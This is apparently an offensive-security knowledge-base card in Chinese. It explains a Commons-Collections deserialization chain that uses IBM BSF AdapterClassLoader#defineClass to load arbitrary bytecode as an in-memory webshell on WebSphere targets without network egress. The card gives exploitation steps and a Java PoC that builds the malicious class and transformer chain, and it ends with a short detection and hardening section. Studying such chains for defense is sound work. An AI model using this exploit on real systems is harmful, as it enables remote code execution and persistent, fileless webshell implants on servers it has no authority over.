---
id: web-java-classloader-deser-cc-adapterclassloader-defineclass-memshell
title: CC 反射链调用 IBM BSF AdapterClassLoader#defineClass：无 TemplatesImpl、不出网时反序列化加载任意字节码
type: scenario
domain: web
path: web/java/classloader
technique: cc-invokertransformer-adapterclassloader-defineclass
tags:
- java
- deserialization
- classloader
- commons-collections
- invokertransformer
- defineclass
- ibm
- bsf
- websphere
- memshell
- no-egress
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1116
  verified_at: '2026-12-13T04:26:43+08:00'
  notes: 已对照原文27张PPT图核对：10号图标明ibm无template不出网场景；12号图为AdapterClassLoader#defineClass源码；13号图CC链getDeclaredConstructor-newInstance-defineClass-r-bytes-newInstance加Javassist构造器exec并弹出计算器；14号图为WebSphere WAS ND环境SOAP请求响应500与进程列表。卡片链构造与疑似不符点类名r与构造器s已在卡内按一致写法修正。与loader选型卡及Rhino defineClass回显卡为同一反射defineClass原语但loader与环境不同，独立价值成立。未执行PoC
url: /docs/web/java/classloader/web-java-classloader-deser-cc-adapterclassloader-defineclass-memshell/
draft: false
kb_aliases:
- AdapterClassLoader defineClass
- IBM BSF 类加载
- WebSphere 反序列化内存马
- 无 TemplatesImpl 类加载
- CC 反射 defineClass
- 不出网内存马
---

## 一句话结论

当目标无法使用 TemplatesImpl（如 IBM JVM/WebSphere 环境没有 `com.sun.org.apache.xalan...TemplatesImpl`）且不出网、不能用 JNDI 远程加载时，只要 classpath 存在 IBM BSF 的 `com.ibm.bsf.util.event.generator.AdapterClassLoader`（提供 public 的 `defineClass(String, byte[])`），就可用标准 CC 链（LazyMap + TiedMapEntry + ChainedTransformer + InvokerTransformer）反射完成 `getDeclaredConstructor → newInstance → defineClass(name, bytes) → newInstance`，把任意字节码定义并实例化为内存马，全程不出网、不落盘。

## 原理

- **CC 链的反射调用能力**：Commons-Collections 的 `InvokerTransformer` 可对输入对象反射调用任意 public 方法（方法名、参数类型、实参均可控），`ChainedTransformer` 把多次调用串起来，前一环的返回值作为后一环的输入。触发点仍是标准 `LazyMap.decorate + TiedMapEntry + HashSet` 反序列化路径（`TiedMapEntry.hashCode → LazyMap.get → ChainedTransformer.transform`）。
- **为什么选 AdapterClassLoader**：`com.ibm.bsf.util.event.generator.AdapterClassLoader` 继承 `ClassLoader` 并暴露 `public synchronized Class defineClass(String, byte[])`，是现成的类定义入口；它随 IBM 产品（如 WebSphere/BSF 运行时）进入 classpath。与 TemplatesImpl 不同，它不要求恶意类继承 `AbstractTranslet`，也不依赖 JDK 内部的 Xalan 实现——IBM J9/WebSphere 环境恰恰没有 `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`，这条路补上了"无模板可用"的空缺。
- **链的构造**：`ConstantTransformer(AdapterClassLoader.class)` → `InvokerTransformer("getDeclaredConstructor", ...)` → `InvokerTransformer("newInstance", ...)` 得到加载器实例 → `InvokerTransformer("defineClass", {String.class, byte[].class}, {"r", bytes})` 定义恶意类并返回 `Class` → 再接一个 `InvokerTransformer("newInstance", ...)` 实例化该类，触发其无参构造器里的命令执行/内存马注册逻辑 → 链尾 `ConstantTransformer(new HashSet())` 返回非空对象，满足 hashCode 触发路径的后续处理。
- **不出网/无文件优势**：字节码直接作为 `byte[]` 放在序列化 payload 对象图里，类定义发生在目标 JVM 内存中，不依赖远程 HTTP/JNDI、不写文件；只要反序列化入口可用且 CC 依赖存在即可。
- **验证方式**：Javassist `ClassPool.makeClass` 生成类，构造器写入命令执行，`toBytecode()` 取字节码接入上述链，反序列化后计算器弹出，证明 defineClass + newInstance 链成立。

## 触发条件

- 目标存在反序列化入口，且 classpath 有可用 Commons-Collections（能构造 InvokerTransformer/ChainedTransformer/LazyMap 链；无 CC 时需换等价反射链）。
- classpath 存在 `com.ibm.bsf.util.event.generator.AdapterClassLoader`（典型为 IBM WebSphere/BSF 环境），其无参构造器与 `defineClass(String, byte[])` 均为 public、可反射调用。
- TemplatesImpl 不可用（IBM JVM 无 Xalan translet 路径）或目标不出网（JNDI/远程类加载不可行），否则优先常规 loader。
- 攻击者可生成恶意类字节码（Javassist/ASM 或手工）。

## 利用步骤

1. 确认反序列化入口与 CC 依赖；确认目标 classpath 有 IBM BSF 的 AdapterClassLoader（IBM 产品指纹、依赖清单、报错信息）。
2. 用 Javassist 生成恶意类 `r`：无参构造器内放命令执行或内存马注册逻辑（构造器名必须与类名一致），`toBytecode()` 取字节码。
3. 构造 `Transformer[]`：`ConstantTransformer(AdapterClassLoader.class)` → `getDeclaredConstructor` → `newInstance` → `defineClass("r", bytes)` → `newInstance` → `ConstantTransformer(new HashSet())`。
4. 用 `LazyMap.decorate(new HashMap(), new ChainedTransformer(transformers))` + `TiedMapEntry(lazyMap, "foo")` 组装，反射把 `HashSet` 内部元素替换为 entry。
5. 序列化后投递到反序列化入口（本例为 WebSphere 的 SOAP/序列化端点），观察命令执行或内存马路由。

## PoC

```java
ClassPool pool = ClassPool.getDefault();
CtClass clazz = pool.makeClass("r");
clazz.getClassFile().setMajorVersion(50);
clazz.addConstructor(CtNewConstructor.make(
    "public r() { java.lang.Runtime.getRuntime().exec(\"calc\"); }", clazz));
byte[] bytes = clazz.toBytecode();

Transformer[] transformers = new Transformer[] {
    new ConstantTransformer(AdapterClassLoader.class),
    new InvokerTransformer("getDeclaredConstructor", new Class[]{Class[].class}, new Object[]{new Class[0]}),
    new InvokerTransformer("newInstance", new Class[]{Object[].class}, new Object[]{new Object[0]}),
    new InvokerTransformer("defineClass", new Class[]{String.class, byte[].class}, new Object[]{"r", bytes}),
    new InvokerTransformer("newInstance", new Class[]{}, new Object[]{}),
    new ConstantTransformer(new HashSet())
};
final Map lazyMap = LazyMap.decorate(new HashMap(), new ChainedTransformer(transformers));
TiedMapEntry entry = new TiedMapEntry(lazyMap, "foo");
HashSet map = new HashSet(1);
map.add("foo");
// 反射将 map 中元素替换为 entry 后，序列化 map 投递
```

类名与构造器名需一致（上例类 `r`/构造器 `r()`）；要注册内存马时把构造器体换成对应注册逻辑。

## 变体与关联

- **变体（加载器替换）**：任何提供 public `defineClass` 且可无参实例化的 `ClassLoader` 子类都能套同一链式模型；IBM BSF 的 AdapterClassLoader 只是"无 TemplatesImpl 环境"下的一例。
- **变体（逻辑位置）**：若 defineClass 后不接 `newInstance`，则只完成类加载与初始化，内存马逻辑须写在静态代码块；接了 `newInstance` 才能触发构造器逻辑。
- **变体（字节码来源）**：字节码可由 Javassist 现场生成，或由内存马生成器产出后嵌入对象图。
- **关联**：[[web-java-classloader-deserialization-memshell-loader-selection]]（TemplatesImpl/BCEL/Groovy 等 loader 选型，本卡是其未覆盖的 IBM 环境补充）；[[web-java-deserialization-jndi-tomcat-filter-memshell]]（有出网时走 JNDI 加载）；[[web-java-framework-spring-interceptor-memshell-antsword-fresh-classloader]]（自定义 ClassLoader defineClass 注入）；[[web-java-expression-spel-restricted-reflection-memshell]]（表达式侧反射 defineClass 的同类思路）。
- **边界**：目标不是 IBM 环境、classpath 无 AdapterClassLoader 时不成立；`defineClass` 若非 public，InvokerTransformer（基于 getMethod）无法直接调用，需改为反射 setAccessible 或换其它入口。

## 检测与防御

- **反序列化侧**：使用反序列化白名单/类过滤，阻断 ChainedTransformer/LazyMap/TiedMapEntry 组合；移除不必要的 Commons-Collections gadget 依赖。
- **类加载监控**：RASP/Agent 监控 `ClassLoader.defineClass` 调用栈，重点告警来自反序列化（`readObject`/`transform`）的 defineClass；对 `com.ibm.bsf.util.event.generator.AdapterClassLoader` 的加载与调用建立黑名单/告警。
- **环境加固**：IBM 产品及时打补丁；清理/隔离不需要的 BSF 组件；限制出站与不明类加载；排查内存马注册点（Filter/Servlet/Listener）并轮换凭据。
